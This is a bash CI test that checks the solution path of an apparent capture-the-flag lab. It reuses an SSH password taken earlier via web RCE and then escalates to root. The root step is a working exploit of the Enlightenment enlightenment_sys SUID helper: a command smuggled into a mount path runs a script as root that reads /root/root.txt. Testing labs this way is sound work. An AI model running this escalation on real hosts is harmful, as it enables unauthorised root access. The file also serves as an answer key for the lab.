#!/usr/bin/env bash
set -euo pipefail
stage="${BOARDLIGHT_LINUX_STAGE:-root}"
if [[ "$stage" != user && "$stage" != root ]]; then echo "BOARDLIGHT_LINUX_STAGE must be user or root" >&2; exit 2; fi

# This test consumes the credential extracted by the preceding native Web RCE.
# From this point onward all player-visible operations use the real SSH service.
credential_file="${BOARDLIGHT_CREDENTIAL_FILE:-/tmp/boardlight-ssh-password}"
test -s "$credential_file"
password="$(cat "$credential_file")"
test -n "$password"
echo "::add-mask::$password"

sudo apt-get update -qq
sudo apt-get install -qq -y sshpass >/dev/null

ssh_args=(
  -o StrictHostKeyChecking=no
  -o UserKnownHostsFile=/dev/null
  -o ConnectTimeout=10
  -o LogLevel=ERROR
  -p 10022
)

expected_user="$(cat labs/boardlight/flags/user.txt)"
actual_user="$(sshpass -p "$password" ssh "${ssh_args[@]}" \
  larissa@127.0.0.1 'cat /home/larissa/user.txt')"
test "$actual_user" = "$expected_user"
echo "PASS: Web-disclosed application credential authenticated over SSH and returned exact User Flag"
# The User Challenge stops at larissa and must not inherit root privileges.
sshpass -p "$password" ssh "${ssh_args[@]}" larissa@127.0.0.1 'test ! -r /root/root.txt'
if [[ "$stage" == user ]]; then
  echo "PASS: User Challenge stopped after Web + larissa Flags; Root Flag remains unreadable"
  exit 0
fi

expected_root="$(cat labs/boardlight/flags/root.txt)"
# Verify the SSH identity cannot read the protected Root Flag before escalation.
sshpass -p "$password" ssh "${ssh_args[@]}" larissa@127.0.0.1 \
  'test ! -r /root/root.txt'

# Trigger the real Enlightenment SUID helper over the same SSH session.
# The proof is written only if the helper's actual effective UID is zero.
sshpass -p "$password" ssh "${ssh_args[@]}" larissa@127.0.0.1 'bash -s' <<'REMOTE'
set -eu
helper=/usr/lib/x86_64-linux-gnu/enlightenment/utils/enlightenment_sys
test -u "$helper"
mkdir -p /tmp/net "/tmp/;/tmp/boardlight-ci-proof"
printf '%s\n' \
  '#!/bin/sh' \
  'id -u > /tmp/boardlight-ci-proof-uid' \
  'cat /root/root.txt > /tmp/boardlight-ci-proof-flag' \
  'chmod 0644 /tmp/boardlight-ci-proof-uid /tmp/boardlight-ci-proof-flag' \
  > /tmp/boardlight-ci-proof
chmod 0700 /tmp/boardlight-ci-proof
set +e
"$helper" /bin/mount -o noexec,nosuid,utf8,nodev,iocharset=utf8,utf8=0,utf8=1,uid="$(id -u)", "/dev/../tmp/;/tmp/boardlight-ci-proof" /tmp///net 2>&1
helper_status=$?
set -e
echo "Enlightenment helper exit status: $helper_status"
test -s /tmp/boardlight-ci-proof-uid
test "$(cat /tmp/boardlight-ci-proof-uid)" = 0
test -s /tmp/boardlight-ci-proof-flag
REMOTE

actual_root="$(sshpass -p "$password" ssh "${ssh_args[@]}" \
  larissa@127.0.0.1 'cat /tmp/boardlight-ci-proof-flag')"
test "$actual_root" = "$expected_root"
echo "PASS: Same SSH foothold used native Enlightenment SUID to obtain exact Root Flag"
